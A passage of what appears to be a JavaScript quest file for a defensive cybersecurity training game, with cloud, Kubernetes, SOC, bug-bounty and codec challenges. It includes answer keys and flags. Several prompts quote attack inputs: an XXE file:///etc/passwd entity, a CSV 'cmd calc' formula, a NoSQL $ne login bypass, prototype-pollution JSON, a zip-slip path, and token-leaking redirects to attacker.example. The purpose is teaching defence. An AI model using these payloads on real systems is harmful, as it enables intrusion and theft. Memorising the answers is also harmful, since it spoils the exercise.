    'Run: cat lab_cloud_iam.json and inspect the Action field.', 'cat',
    'Replace wildcard IAM permissions like s3:* on Resource:* with explicit least-privilege bucket/prefix ARNs.'),

  makeQuest(128, 'hard', 'Cyber Range // lab-cloud-03', 'Box #3 Stage 2: Cloud Metadata SSRF Hardening',
    'Cyber-Range Target [lab-cloud-03.fs.local]: An SSRF flaw tries to fetch 169.254.169.254/latest/meta-data/ without custom headers. Enforcing which AWS Instance Metadata Service version requires a session PUT token and blocks simple GET SSRF?',
    ['imdsv2', 'v2'],
    '6-character name: IMDS + version 2.', 'status',
    'Enforcing IMDSv2 (HttpTokens=required) with hop-limit=1 eliminates classic single-GET SSRF credential theft in cloud VMs.'),

  makeQuest(129, 'hard', 'Cyber Range // lab-cloud-03', 'Box #3 Stage 3: XOR Cloud Keystream Extraction',
    `Cyber-Range Target [lab-cloud-03.fs.local]: Recovered obfuscated IAM recovery token XORed with single byte 0x3C -> "${xorHex('FS{CLOUD_ZERO_TRUST}', 0x3c)}". Decrypt using built-in "xor" tool.`,
    ['fs{cloud_zero_trust}', 'cloud_zero_trust'],
    'Run: xor 0x3c <hex bytes>', 'xor',
    'Single-byte XOR is trivially reversible; store cloud recovery secrets inside hardware-backed KMS/HSM envelopes only.'),

  makeQuest(130, 'hard', 'Cyber Range // lab-k8s-04', 'Box #4 Stage 1: Container Escape Manifest Audit',
    'Cyber-Range Target [lab-k8s-04.fs.local]: Run "scan lab-k8s-04" and read "cat lab_k8s_pod.yaml". Which boolean securityContext field allows the container full root capabilities and host device access?',
    ['privileged', 'privileged: true'],
    'Run: cat lab_k8s_pod.yaml and look under securityContext.', 'cat',
    'Running Kubernetes pods with privileged:true allows trivial container-to-node escapes; enforce Pod Security Standards (Restricted).'),

  makeQuest(131, 'hard', 'Cyber Range // lab-k8s-04', 'Box #4 Stage 2: Host Filesystem Volume Exposure',
    'Cyber-Range Target [lab-k8s-04.fs.local]: Inside "lab_k8s_pod.yaml", which Kubernetes volume type mounts the underlying worker node\'s root filesystem ("/") directly into the container?',
    ['hostpath', 'hostpath:'],
    '8-letter camelCase Kubernetes volume key (host____).', 'cat',
    'Block hostPath mounts via OPA Gatekeeper / Kyverno admission policies so compromised pods cannot read node /etc or kubelet keys.'),

  makeQuest(132, 'hard', 'Cyber Range // lab-k8s-04', 'Box #4 Stage 3: Immutable Container Rootfs Flag',
    'Cyber-Range Target [lab-k8s-04.fs.local]: Which Kubernetes securityContext boolean prevents attackers from dropping webshells or modifying binaries inside a running container filesystem?',
    ['readonlyrootfilesystem', 'readonlyrootfilesystem: true'],
    'CamelCase flag combining readOnly + Root + Filesystem.', 'status',
    'Setting readOnlyRootFilesystem:true + allowPrivilegeEscalation:false + runAsNonRoot:true breaks most post-exploitation droppers.'),

  makeQuest(133, 'elite', 'Cyber Range // lab-soc-05', 'Box #5 Stage 1: EDR Living-off-the-Land Hunt',
    'Cyber-Range Target [lab-soc-05.fs.local]: Run "scan lab-soc-05" and inspect "cat lab_soc_edr.log". Which native Windows binary abused to download a remote payload represents a classic LOLBin alert?',
    ['certutil', 'certutil.exe'],
    'Run: cat lab_soc_edr.log — check the suspicious parent-child process.', 'cat',
    'Monitoring LOLBins (certutil, bitsadmin, mshta, curl/wget spawned by web workers) catches fileless staging before encryption begins.'),

  makeQuest(134, 'elite', 'Cyber Range // lab-soc-05', 'Box #5 Stage 2: Multi-Layer Exfil Artifact Unwrap',
    `Cyber-Range Target [lab-soc-05.fs.local]: The EDR log captured a reversed Base64-in-Hex exfil beacon: "${hex(rev(b64('FS{SOC_APEX_HUNT}')))}". Chain hex2txt -> rev -> b64dec to extract the flag!`,
    ['fs{soc_apex_hunt}', 'soc_apex_hunt'],
    'Chain 3 built-in tools: hex2txt <hex> -> rev <out> -> b64dec <out>', 'hex2txt',
    'Real adversaries layer trivial encodings to evade regex SIEM alerts; analysts chain CLI transforms cleanly without leaking data to external sites.'),

  makeQuest(135, 'elite', 'Cyber Range // lab-soc-05', 'Box #5 Stage 3: Active Lateral Movement Containment',
    'Cyber-Range Target [lab-soc-05.fs.local]: After confirming host compromise via EDR telemetry, what immediate network-level action isolates the infected endpoint while keeping the EDR management channel alive for forensic triage?',
    ['host isolation', 'network isolation', 'edr isolation', 'quarantine', 'isolate'],
    'Two words: Host _________ (or quarantine).', 'status',
    'EDR host isolation cuts attacker C2 and lateral SMB/SSH spread instantly without rebooting volatile RAM evidence.'),

  /* ==================== BIG ARENA EXPANSION: ORIGINAL BUG-BOUNTY TRIAGE OPS (136 - 150) ==================== */
  makeQuest(136, 'easy', 'Bounty Triage Ops', 'Bounty #01: Recognizing IDOR vs Intended Access',
    'Bounty Report #B-01: A researcher changes "/profile?user=500" to "/profile?user=501" and views another customer\'s private tax ID & address without authorization. What 4-letter vulnerability acronym classifies this report?',
    ['idor', 'bola'],
    'Insecure Direct Object Reference (4 letters, or OWASP BOLA).', 'bounties',
    'Always verify object ownership server-side from the authenticated session token, never trusting client-supplied IDs.'),

  makeQuest(137, 'easy', 'Bounty Triage Ops', 'Bounty #02: OAuth Open Redirect Token Theft',
    'Bounty Report #B-02: An OAuth login flow accepts any domain in "?redirect_uri=https://attacker.example" and sends the authorization code there. What strict allowlist control fixes this flaw?',
    ['exact match', 'allowlist', 'whitelist', 'strict allowlist', 'exact redirect_uri'],
    'Enforce an _____ match allowlist of registered callback URIs.', 'bounties',
    'OAuth providers must enforce exact string matching on registered redirect_uri values and require PKCE (S256).'),

  makeQuest(138, 'normal', 'Bounty Triage Ops', 'Bounty #03: Dangling CNAME Subdomain Takeover',
    'Bounty Report #B-03: "promo.company.example" has a DNS CNAME pointing to a deleted cloud hosting app, letting anyone claim that cloud app and serve phishing under company.example. Name this 2-word vulnerability.',
    ['subdomain takeover'],
    'Two words: Subdomain ________.', 'bounties',
    'Always remove DNS CNAME/A records BEFORE decommissioning external SaaS, GitHub Pages, or cloud storage buckets.'),

  makeQuest(139, 'normal', 'Bounty Triage Ops', 'Bounty #04: GraphQL Schema Exposure Triage',
    'Bounty Report #B-04: Sending "{ __schema { types { name } } }" to /graphql in production dumps every internal mutation and hidden admin query. What GraphQL feature must be disabled in production?',
    ['introspection', 'graphql introspection'],
    '13-letter GraphQL schema discovery feature.', 'bounties',
    'Disable GraphQL introspection, enforce query depth/cost limits, and apply field-level authorization resolvers.'),

  makeQuest(140, 'normal', 'Bounty Triage Ops', 'Bounty #05: Client-Side JS Secret Exposure',
    'Bounty Report #B-05: Automated triage spotted a live cloud storage secret key embedded inside "/static/app.bundle.js". What is the FIRST mandatory incident action BEFORE pushing a code cleanup commit?',
    ['revoke', 'rotate', 'revoke and rotate', 'rotate key', 'revoke key'],
    '6-letter word: Immediately ______ / rotate the exposed key.', 'bounties',
    'Git history and CDN caches preserve leaked keys forever — always revoke and rotate credentials first, then remove from code & move server-side.'),

  makeQuest(141, 'normal', 'Bounty Triage Ops', 'Bounty #06: Web Cache Poisoning Header Audit',
    'Bounty Report #B-06: A CDN caches a page keyed only by URL path, while the backend reflects unkeyed header "X-Forwarded-Host" into a <script src> tag, poisoning every visitor. What is this 3-word attack class?',
    ['web cache poisoning', 'cache poisoning'],
    'Three words: Web _____ Poisoning.', 'bounties',
    'Ignore unkeyed forwarding headers in HTML link generation or include them explicitly in the CDN cache key.'),

  makeQuest(142, 'normal', 'Bounty Triage Ops', 'Bounty #07: Race Condition (TOCTOU) Double-Spend',
    'Bounty Report #B-07: Sending 20 concurrent HTTP/2 POST requests to "/redeem-giftcard" succeeds 6 times before the database updates "used=true". What database locking / concurrency control stops this TOCTOU race?',
    ['atomic transaction', 'row lock', 'select for update', 'unique constraint', 'transaction', 'optimistic locking', 'mutex'],
    'Use an ______ transaction / SELECT FOR UPDATE row lock / unique constraint.', 'bounties',
    'Prevent financial race conditions with database-level unique constraints or atomic conditional UPDATE ... WHERE used=false.'),

  makeQuest(143, 'normal', 'Bounty Triage Ops', 'Bounty #08: Dangerous CORS Reflection Combo',
    'Bounty Report #B-08: An authenticated banking API reflects any attacker "Origin" header into "Access-Control-Allow-Origin" AND also returns which boolean CORS header that allows cross-origin cookie theft?',
    ['access-control-allow-credentials', 'allow-credentials', 'credentials'],
    'Full header: Access-Control-Allow-___________: true', 'bounties',
    'Never reflect untrusted Origin headers when Access-Control-Allow-Credentials: true is enabled; compare against an exact allowlist.'),

  makeQuest(144, 'hard', 'Bounty Triage Ops', 'Bounty #09: Mass Assignment Privilege Escalation',
    'Bounty Report #B-09: Updating profile settings via PUT /api/user accepts extra JSON field {"role":"admin"} and binds it directly to the ORM model. Name this 2-word OWASP API vulnerability.',
    ['mass assignment', 'bopla'],
    'Two words: ____ Assignment (OWASP API3 BOPLA).', 'bounties',
    'Use strict allowlisted DTO schemas (e.g., Zod/Pydantic) on every API write endpoint instead of binding raw request bodies to models.'),

  makeQuest(145, 'hard', 'Bounty Triage Ops', 'Bounty #10: XML External Entity (XXE) Remediation',
    'Bounty Report #B-10: An invoice XML parser resolves "<!ENTITY xxe SYSTEM \'file:///etc/passwd\'>". What 3-letter XML feature must be disabled in the parser configuration to kill XXE completely?',
    ['dtd', 'dtds', 'external entities', 'doctype'],
    '3-letter acronym for Document Type Definition.', 'bounties',
    'Disable DTD / DOCTYPE declarations and external entity resolution in every XML parser — or migrate data APIs to strict JSON.'),

  makeQuest(146, 'hard', 'Bounty Triage Ops', 'Bounty #11: Second-Order SQL Injection Trace',
    'Bounty Report #B-11: A signup form safely stores username "admin\'--" via parameterized SQL, but a nightly reporting job concatenates that stored username into raw SQL. What single coding rule stops BOTH first-order and second-order SQLi?',
    ['parameterized queries', 'prepared statements', 'parameterized', 'bind parameters'],
    'Use _____________ queries / prepared statements everywhere — even on DB-sourced values.', 'bounties',
    'Treat data read back from your own database as untrusted; use parameterized queries on every SQL statement without exception.'),

  makeQuest(147, 'hard', 'Bounty Triage Ops', 'Bounty #12: Prototype Pollution Hardening (JS/Node)',
    'Bounty Report #B-12: A recursive JSON merge utility lets attackers inject {"__proto__":{"isAdmin":true}}, polluting Object.prototype across the Node.js process. Which JS method creates a dictionary with NO prototype chain?',
    ['object.create(null)', 'map', 'new map()'],
    'JavaScript built-in: Object.create(____) (or Map).', 'bounties',
    'Reject __proto__, constructor, and prototype keys during recursive merges and store untrusted lookup dictionaries in Map or Object.create(null).'),

  makeQuest(148, 'hard', 'Bounty Triage Ops', 'Bounty #13: SSRF DNS Rebinding Mitigation',
    'Bounty Report #B-13: An SSRF filter resolves a domain once (public IP passes), then fetch() resolves it a second time 10ms later to 127.0.0.1 (TTL=0). How do you defeat DNS rebinding cleanly?',
    ['pin ip', 'connect by ip', 'validate resolved ip', 'ip pinning', 'resolve once'],
    'Resolve DNS once, verify the IP is not private/loopback, and ___/connect directly to that validated IP.', 'bounties',
    'Pin the verified public IP directly in the outbound socket/dispatcher and block redirects to RFC1918/link-local/loopback CIDR ranges.'),

  makeQuest(149, 'elite', 'Bounty Triage Ops', 'Bounty #14: Live CVSS v3.1 Base Score Triage',
    'Bounty Report #B-14: Use TerminalDeck\'s built-in CVSS calculator ("cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H") for an unauthenticated remote code execution vulnerability. Submit the exact numeric Base Score (e.g. 9.8).',
    ['9.8', '9.8 critical', 'critical 9.8'],
    'Run built-in tool: cvss AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H', 'cvss',
    'Accurate CVSS v3.1 scoring aligns bounty payouts, SLA patch deadlines, and executive risk communication cleanly.'),

  makeQuest(150, 'elite', 'Bounty Triage Ops', 'Bounty #15: Constant-Time HMAC Verification + World Key',
    `Bounty Report #B-15: Comparing HMAC/API secrets with "===" leaks timing byte-by-byte. Decode the bounty verification artifact "${b64(atbash('FS{CONSTANT_TIME_OK}'))}" (b64dec -> atbash) to confirm constant-time security!`,
    ['fs{constant_time_ok}', 'constant_time_ok'],
    'Run built-in tools: b64dec <token> -> atbash <output>', 'b64dec',
    'Always verify HMAC signatures and secret tokens with crypto.timingSafeEqual() to eliminate timing side-channel leaks.'),

  /* ==================== +50 EXPANSION: 35 MORE BUG BOUNTY CHALLENGES (#16-#50) + 15 CRYPTO/CODEC LAB CHALLENGES (151 - 200) ==================== */
  /* --- 15 NEW EASY CHALLENGES (151 - 165) --- */
  makeQuest(151, 'easy', 'Bounty Triage Ops', 'Bounty #16: Clickjacking Framing Defense',
    'Bounty Report #B-16: An attacker embeds a fintech account-deletion page inside an invisible <iframe> to trick users into clicking "Delete Account". Which CSP directive (frame-_________) blocks all cross-origin framing?',
    ['frame-ancestors', 'frame-ancestors none', 'x-frame-options'],
    'CSP directive starting with frame-...', 'bounties',
    'Set Content-Security-Policy: frame-ancestors \'none\' alongside X-Frame-Options: DENY on all sensitive pages.'),

  makeQuest(152, 'easy', 'Bounty Triage Ops', 'Bounty #17: Exposed .git/HEAD Repository Leak',
    'Bounty Report #B-17: Visiting https://shop.example/.git/HEAD returns "ref: refs/heads/main", letting anyone dump the full private source code. What web server rule immediately seals this exposure?',
    ['deny .git', 'block .git', '404', '403', 'remove .git'],
    'Deny/block public HTTP access to dot-directories (/.git) and never deploy .git folders to webroot.', 'bounties',
    'Configure Nginx/Apache to deny all hidden dotfiles (/\\.) and deploy clean build artifacts without .git history.'),

  makeQuest(153, 'easy', 'Bounty Triage Ops', 'Bounty #18: Missing Cookie HttpOnly Flag',
    'Bounty Report #B-18: A session cookie lacks a critical flag, allowing any XSS script to read it via document.cookie. Name this 8-letter cookie security attribute.',
    ['httponly'],
    '8-letter cookie flag combining HTTP + Only.', 'bounties',
    'Mark all authentication cookies HttpOnly; Secure; SameSite=Lax (or Strict) so JavaScript can never exfiltrate them.'),

  makeQuest(154, 'easy', 'Bounty Triage Ops', 'Bounty #19: CSRF SameSite Cookie Attribute',
    'Bounty Report #B-19: A cross-site POST form silently triggers an email change because the session cookie is sent on third-party requests. Which 8-letter cookie attribute (Strict/Lax) blocks cross-site CSRF cookies?',
    ['samesite', 'samesite=strict', 'samesite=lax'],
    '8-letter attribute: Same____.', 'bounties',
    'Combine SameSite=Lax/Strict cookies with server-validated synchronizer CSRF tokens for layered anti-CSRF defense.'),

  makeQuest(155, 'easy', 'Bounty Triage Ops', 'Bounty #20: Sensitive Data in URL Query String',
    'Bounty Report #B-20: Password reset tokens appear in "/reset?token=secret123", leaking via browser history, server logs, and Referer headers. Which HTTP method & location should carry secrets instead of GET query strings?',
    ['post body', 'post', 'header', 'authorization header'],
    'Send tokens inside a ____ body or Authorization header, never in URL query params.', 'bounties',
    'URL query parameters are logged in proxies, CDNs, and Referer headers; pass credentials exclusively in POST bodies or headers.'),

  makeQuest(156, 'easy', 'Bounty Triage Ops', 'Bounty #21: Open Redirect Phishing Pivot',
    'Bounty Report #B-21: Visiting "/logout?next=https://evil.tld" redirects victims smoothly from a trusted domain to a credential harvester. What path format should "?next=" restrict redirects to?',
    ['relative path', 'relative', 'same-origin', 'allowlist'],
    'Allow only ________ paths starting with a single "/" (rejecting "//evil.tld" and full external URLs).', 'bounties',
    'Validate redirect destinations against strict relative paths or an explicit domain allowlist to stop open-redirect phishing.'),

  makeQuest(157, 'easy', 'Bounty Triage Ops', 'Bounty #22: Password Reset Token Entropy',
    'Bounty Report #B-22: Password reset codes are 4-digit numbers (0000–9999) with no rate limit, crackable in under 2 seconds. Name the cryptographic generator requirement (CS____) needed for unguessable tokens.',
    ['csprng', 'randombytes', 'cryptographically secure'],
    '6-letter acronym: Cryptographically Secure Pseudo-Random Number Generator.', 'bounties',
    'Generate reset tokens with >= 128 bits from a CSPRNG (crypto.randomBytes), expire in 15 minutes, and rate-limit strictly.'),

  makeQuest(158, 'easy', 'Bounty Triage Ops', 'Bounty #23: Verbose Stack Trace Disclosure',
    'Bounty Report #B-23: Triggering an invalid ID returns a full Node.js/Python stack trace showing internal file paths, ORM versions, and SQL snippets. What runtime mode must be disabled in production?',
    ['debug', 'debug mode', 'stack trace'],
    '5-letter setting: DEBUG=false.', 'bounties',
    'Disable debug mode in production; log detailed traces server-side while returning generic sanitized error IDs to clients.'),

  makeQuest(159, 'easy', 'Bounty Triage Ops', 'Bounty #24: Account Enumeration via Login Errors',
    'Bounty Report #B-24: /login replies "User not found" vs "Wrong password", allowing attackers to harvest valid customer emails. What should the API return for BOTH cases?',
    ['generic error', 'invalid credentials', 'same message', 'generic message'],
    'Return one _______ message like "Invalid credentials" with uniform timing.', 'bounties',
    'Uniform generic authentication errors and consistent hashing latency prevent automated account enumeration.'),

  makeQuest(160, 'easy', 'Bounty Triage Ops', 'Bounty #25: Missing Rate Limit on OTP Verification',
    'Bounty Report #B-25: A 6-digit login OTP allows unlimited guesses without lockout. What defensive control limits failed attempts per IP and account to stop brute-force guessing?',
    ['rate limiting', 'rate limit', 'lockout', 'throttling'],
    'Two words: ____ Limiting (plus exponential backoff / attempt cap).', 'bounties',
    'Cap OTP verification at 3–5 attempts per issued code, expire within 5 minutes, and apply per-account + per-IP rate limiting.'),

  makeQuest(161, 'easy', 'Codec & Crypto Lab', 'Base32 TOTP Seed Artifact Decode',
    `Codec Lab -> An audit recovered a Base32-encoded defensive tag: "${b32('FS{BASE32_READY}')}". Use TerminalDeck's built-in "b32dec" tool to decode it!`,
    ['fs{base32_ready}', 'base32_ready'],
    'Run built-in decoder: b32dec <string>', 'b32dec',
    'RFC 4648 Base32 is widely used for TOTP authenticator seeds, Tor onion addresses, and case-insensitive forensic tags.'),

  makeQuest(162, 'easy', 'Codec & Crypto Lab', 'ROT47 Obfuscated Config Recovery',
    `Codec Lab -> A suspicious script obfuscated a service tag using ROT47: "${rot47('FS{ROT47_CLEAR}')}". Use TerminalDeck's built-in "rot47" tool to decode it!`,
    ['fs{rot47_clear}', 'rot47_clear'],
    'Run built-in decoder: rot47 <string>', 'rot47',
    'ROT47 rotates all printable ASCII characters (33-126) by 47 positions and is its own inverse — decode cleanly offline in TTY0!'),

  makeQuest(163, 'easy', 'Codec & Crypto Lab', 'Morse Code Covert Beacon Decode',
    `Codec Lab -> Radio/DNS timing telemetry decoded to Morse: "${toMorse('SHIELD UP')}". Use TerminalDeck's built-in "morse-dec" tool to recover the message!`,
    ['shield up', 'shieldup'],
    'Run built-in decoder: morse-dec <morse>', 'morse-dec',
    'Built-in offline decoders eliminate the risk of pasting sensitive CTF or incident artifacts into untrusted web tools.'),

  makeQuest(164, 'easy', 'Codec & Crypto Lab', 'HTML Entity Escaped Payload Inspection',
    'Codec Lab -> Inspect an HTML-entity-encoded tag captured in WAF logs: "&#70;&#83;&#123;&#88;&#83;&#83;&#95;&#79;&#75;&#125;". Run built-in "htmldec" to decode it safely!',
    ['fs{xss_ok}', 'xss_ok'],
    'Run built-in decoder: htmldec <entities>', 'htmldec',
    'Attackers mix decimal/hex HTML entities to slip past naive regex WAF filters; decode entities before signature analysis.'),

  makeQuest(165, 'easy', 'Codec & Crypto Lab', 'Magic Auto-Decoder Reconnaissance',
    `Codec Lab -> Unknown encoded blob intercepted: "${b64(hex('FS{MAGIC_CODEC}'))}". Test TerminalDeck's smart "autodecode" (or chain b64dec -> hex2txt) to unwrap it automatically!`,
    ['fs{magic_codec}', 'magic_codec'],
    'Run: autodecode <blob> (or b64dec -> hex2txt)', 'autodecode',
    'Automated recursive decoding accelerates SOC alert triage when malware stacks multiple encodings together.'),

  /* --- 15 NEW NORMAL CHALLENGES (166 - 180) --- */
  makeQuest(166, 'normal', 'Bounty Triage Ops', 'Bounty #26: Business Logic Negative Quantity Cart Bug',
    'Bounty Report #B-26: Submitting {"item":"laptop","qty":-5} to /api/cart credits $5,000 to the buyer\'s wallet. What server-side input rule fixes negative-quantity price manipulation?',
    ['positive integer', 'validate quantity', 'qty > 0', 'schema validation', 'unsigned integer'],
    'Enforce strict server-side ________ integer validation (qty >= 1) and recalculate totals strictly on the server.', 'bounties',
    'Never trust client-computed prices or unvalidated numeric signs; enforce positive integer bounds and authoritative server pricing.'),

  makeQuest(167, 'normal', 'Bounty Triage Ops', 'Bounty #27: Host Header Password Reset Poisoning',
    'Bounty Report #B-27: Sending "Host: attacker.tld" on /forgot-password causes the server to email a reset link pointing to https://attacker.tld/reset?tok=.... How do you stop Host Header injection?',
    ['hardcode domain', 'allowlist host', 'configured base url', 'server_name', 'base url'],
    'Generate email links from a hardcoded/configured ____ URL instead of req.headers.host.', 'bounties',
    'Always build password-reset and OAuth callback links from an explicit server config constant, never from client Host headers.'),

  makeQuest(168, 'normal', 'Bounty Triage Ops', 'Bounty #28: Stored XSS via SVG File Upload',
    'Bounty Report #B-28: Users can upload ".svg" avatars served inline with Content-Type: image/svg+xml, allowing embedded <script> execution on your main domain. Which Content-Disposition value forces download instead of inline execution?',
    ['attachment', 'content-disposition: attachment'],
    '10-letter value: Content-Disposition: __________, or convert uploads to raster WebP/PNG on a separate sandbox domain.', 'bounties',
    'SVGs are executable XML documents — rasterize user avatars to PNG/WebP or serve uploads from an isolated sandbox domain with attachment headers.'),

  makeQuest(169, 'normal', 'Bounty Triage Ops', 'Bounty #29: JWT Weak Secret Brute-Force Audit',
    'Bounty Report #B-29: An HS256 JWT is signed with the dictionary word "secret123", allowing offline forging of admin tokens via hashcat. What minimum bit length should an HS256 signing key have (or switch to RS256/EdDSA)?',
    ['256', '256 bits', '32 bytes'],
    'Matches the SHA-___ output size in bits.', 'bounties',
    'Use at least 256 bits (32 random CSPRNG bytes) for HS256 keys — or asymmetric RS256/EdDSA with rotating JWKS keys.'),

  makeQuest(170, 'normal', 'Bounty Triage Ops', 'Bounty #30: API Excessive Data Exposure (OWASP API3)',
    'Bounty Report #B-30: GET /api/public/comments returns full user objects including passwordHash, homeAddress, and mfaSecret, which the frontend merely hides in CSS. What defensive practice prevents this leak?',
    ['dto', 'field allowlist', 'serialization filter', 'projection', 'select specific fields'],
    'Return explicit allowlisted ___ / response projections instead of raw ORM database entities.', 'bounties',
    'Never serialize raw database models straight to JSON; project only explicitly safe public fields in every API response.'),

  makeQuest(171, 'normal', 'Bounty Triage Ops', 'Bounty #31: Broken Function Level Authorization (BFLA)',
    'Bounty Report #B-31: A regular user discovers that sending DELETE /api/admin/users/42 works because the route only checked isAuthenticated() instead of checking admin role. Name this 4-letter OWASP API5 acronym.',
    ['bfla', 'broken function level authorization'],
    'Broken Function Level Authorization (4 letters).', 'bounties',
    'Enforce explicit role/capability RBAC middleware on every administrative route, defaulting to deny-by-default.'),

  makeQuest(172, 'normal', 'Bounty Triage Ops', 'Bounty #32: CSV Formula Injection in Admin Exports',
    'Bounty Report #B-32: A user sets their profile bio to "=CMD|\' /C calc\'!A0", which executes when staff open the exported CSV report in Excel. How do you neutralize CSV formula cells safely?',
    ['prefix single quote', 'escape leading characters', 'sanitize =', 'quote prefix', 'single quote'],
    'Prefix any cell starting with =, +, -, or @ with a ______ quote (\') or tab character.', 'bounties',
    'Neutralize leading =, +, -, @ characters in exported spreadsheets to stop client-side DDE/formula execution on analyst machines.'),

  makeQuest(173, 'normal', 'Bounty Triage Ops', 'Bounty #33: Path Traversal Zip Slip Extraction',
    'Bounty Report #B-33: Uploading a ZIP containing "../../../../etc/cron.d/evil" overwrites system files during extraction. Name this famous 2-word archive extraction vulnerability (___ Slip).',
    ['zip slip', 'path traversal'],
    'Two words: ___ Slip.', 'bounties',
    'Before writing any extracted archive entry, resolve its canonical realpath and verify path.startsWith(targetDir + path.sep).'),

  makeQuest(174, 'normal', 'Bounty Triage Ops', 'Bounty #34: NoSQL Operator Injection ($ne / $gt)',
    'Bounty Report #B-34: Sending JSON {"user":"admin","pass":{"$ne":""}} to a MongoDB login endpoint bypasses authentication because raw req.body objects reach db.findOne(). What fix eliminates NoSQL operator injection?',
    ['type validation', 'cast to string', 'schema validation', 'strip $', 'zod'],
    'Enforce strict string ____ validation (e.g. typeof pass === "string" / Zod schema) so objects like {$ne:""} are rejected.', 'bounties',
    'Strictly validate primitive scalar types (string/number) on all incoming JSON fields before passing values to NoSQL queries.'),

  makeQuest(175, 'normal', 'Bounty Triage Ops', 'Bounty #35: Unvalidated Webhook Signature Spoofing',
    'Bounty Report #B-35: A payment webhook endpoint "/api/stripe-hook" marks orders paid without checking the Stripe-Signature header, letting anyone forge free orders. What cryptographic tag verifies webhook authenticity?',
    ['hmac', 'hmac-sha256', 'signature verification'],
    '4-letter keyed hash message authentication code (____-SHA256) verified over the raw request body.', 'bounties',
    'Verify raw-body HMAC signatures with constant-time comparison and timestamp replay tolerance on every inbound webhook.'),

  makeQuest(176, 'normal', 'Bounty Triage Ops', 'Bounty #36: SSRF via PDF / Headless Chrome HTML-to-PDF',
    'Bounty Report #B-36: An invoice generator renders user HTML inside Headless Chrome, allowing <iframe src="file:///etc/passwd"> to appear inside the downloaded PDF. What Chrome flag/network control isolates PDF workers?',
    ['network isolation', 'disable file access', 'sandbox', 'block local file', 'egress firewall'],
    'Run HTML-to-PDF inside an isolated _______ / container with zero internal network egress and no file:// access.', 'bounties',
    'HTML-to-PDF renderers execute arbitrary HTML/JS — isolate them in egress-blocked, non-privileged ephemeral sandboxes.'),

  makeQuest(177, 'normal', 'Codec & Crypto Lab', 'Vigenere Cipher Decryption Lab',
    `Codec Lab -> Intercepted insider note encrypted via Vigenere cipher with key "CYBER": "${vigenereEnc('WHITEHATDEFENSE', 'CYBER')}". Use built-in "vigenere-dec CYBER <text>" to decrypt!`,
    ['whitehatdefense', 'fs{whitehatdefense}'],
    'Run built-in tool: vigenere-dec CYBER <ciphertext>', 'vigenere-dec',
    'Polyalphabetic Vigenere ciphers defeat single-shift Caesar guessing, yet fall quickly once key length and frequency patterns are analyzed.'),

  makeQuest(178, 'normal', 'Codec & Crypto Lab', 'Repeating-Key XOR Stream Recovery',
    `Codec Lab -> Malware config XORed with repeating ASCII key "KEY": "${xorKeyHex('FS{MULTI_XOR_OK}', 'KEY')}". Decrypt using TerminalDeck's built-in "xor KEY <hex>" command!`,
    ['fs{multi_xor_ok}', 'multi_xor_ok'],
    'Run built-in tool: xor KEY <hex bytes>', 'xor',
    'Repeating-key XOR is common in commodity malware configs and loaders; use built-in hex/ASCII XOR tooling to extract IOCs fast.'),

  makeQuest(179, 'normal', 'Codec & Crypto Lab', 'ASCII Decimal Array Reconstruction',
    'Codec Lab -> Obfuscated JavaScript String.fromCharCode() array captured in WAF alert: "70 83 123 68 69 67 95 79 75 125". Use built-in "dec2txt" to inspect the payload!',
    ['fs{dec_ok}', 'dec_ok'],
    'Run built-in tool: dec2txt 70 83 123 68 69 67 95 79 75 125', 'dec2txt',
    'Attackers hide XSS and dropper strings inside decimal char-code arrays to dodge literal string rules — decode cleanly with dec2txt.'),

  makeQuest(180, 'normal', 'Codec & Crypto Lab', 'URL + Base64 Double-Decode Triage',
    `Codec Lab -> Suspicious OAuth state parameter intercepted: "${urlEnc(b64('FS{OAUTH_CLEAN}'))}". Chain "urldec" -> "b64dec" (or "autodecode") to inspect it safely!`,
    ['fs{oauth_clean}', 'oauth_clean'],
    'Run: urldec <str> -> b64dec <out> (or autodecode <str>)', 'urldec',
    'OAuth state parameters frequently wrap Base64 inside URL percent-encoding; inspecting them reveals CSRF/open-redirect tampering.'),

  /* --- 10 NEW HARD CHALLENGES (181 - 190) --- */
  makeQuest(181, 'hard', 'Bounty Triage Ops', 'Bounty #37: HTTP Request Smuggling (CL.TE Desync)',
    'Bounty Report #B-37: A front-end proxy honors Content-Length while the back-end honors Transfer-Encoding: chunked, letting attackers smuggle a second request into another user\'s socket. What modern protocol eliminates classic HTTP/1.1 CL.TE smuggling end-to-end?',
    ['http/2', 'http2', 'h2'],
    'Binary framed HTTP version (HTTP/_) used end-to-end without HTTP/1.1 downgrade.', 'bounties',
    'Use HTTP/2 end-to-end where possible, reject ambiguous requests containing both Content-Length and Transfer-Encoding, and normalize headers.'),

  makeQuest(182, 'hard', 'Bounty Triage Ops', 'Bounty #38: OAuth PKCE Missing Code-Interception Defense',
    'Bounty Report #B-38: A mobile app uses OAuth Authorization Code flow without PKCE, allowing a rogue local app on Android/iOS to hijack the custom URI scheme callback code. What 4-letter RFC 7636 extension stops code interception?',
    ['pkce', 's256'],
    'Proof Key for Code Exchange (4 letters, using S256 challenge).', 'bounties',
    'Always require OAuth 2.1 PKCE (code_challenge_method=S256) on mobile, SPA, and desktop apps to prevent authorization-code theft.'),

  makeQuest(183, 'hard', 'Bounty Triage Ops', 'Bounty #39: Server-Side Template Injection (SSTI) Defense',
    'Bounty Report #B-39: Passing user-controlled text directly into Jinja2 Template(user_input).render() lets "{{7*7}}" evaluate to 49 and escalate to RCE. How do you pass user data safely to templates?',
    ['template variable', 'context variable', 'sandbox', 'never concatenate template', 'render_template'],
    'Pass user strings strictly as data _______ variables (e.g. render_template("page.html", name=user_input)), never as template source!', 'bounties',
    'Keep template syntax strictly developer-owned and bind user input exclusively as escaped context data variables.'),

  makeQuest(184, 'hard', 'Bounty Triage Ops', 'Bounty #40: Subdomain Cookie Tossing Defense',
    'Bounty Report #B-40: A compromised blog at blog.company.dev sets a malicious session cookie scoped to Domain=.company.dev, overwriting app.company.dev\'s login session. Which 8-character cookie prefix guarantees a cookie is host-only, Secure, and Path=/?',
    ['__host-', '__host'],
    'Starts with two underscores: __Host- (case-sensitive prefix).', 'bounties',
    'Prefixing critical session cookies with __Host- forces browsers to enforce Secure, Path=/, and strict host-only scoping.'),

  makeQuest(185, 'hard', 'Bounty Triage Ops', 'Bounty #41: WebSocket Cross-Site Hijacking (CSWSH)',
    'Bounty Report #B-41: A cookie-authenticated wss://api.app.dev/socket ignores the HTTP Upgrade Origin header, letting any malicious website open a live socket as the victim. Which header must the WebSocket server strictly allowlist on handshake?',
    ['origin', 'origin header'],
    '6-letter HTTP request header sent by browsers during WebSocket handshake.', 'bounties',
